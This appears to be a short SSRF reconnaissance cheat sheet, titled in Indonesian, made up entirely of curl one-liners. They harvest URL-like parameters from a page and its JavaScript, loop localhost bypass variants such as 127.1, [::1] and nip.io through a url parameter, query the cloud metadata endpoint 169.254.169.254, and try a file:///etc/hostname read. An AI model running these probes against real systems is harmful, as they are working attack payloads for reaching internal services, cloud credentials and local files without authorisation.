# Dork parameter SSRF (≤25 baris)
- `curl -s "$URL" | grep -oE 'src="[^"]+"|href="[^"]+"' | head`
- `curl -s "$URL/static/main.js" | grep -oE '"[^"]*(url|src|image|webhook|avatar)[^"]*"' | sort -u`
- `for h in 127.0.0.1 localhost 127.1 0.0.0.0 '[::1]' '127.0.0.1.nip.io'; do curl -s -o /dev/null -w "$h %{http_code}\n" "$URL?url=http://$h:8899/x"; sleep 2; done`
- `curl -s "$URL?url=http://169.254.169.254/latest/meta-data/"`
- `curl -s -o /dev/null -w "%{http_code}\n" "$URL?url=file:///etc/hostname"`
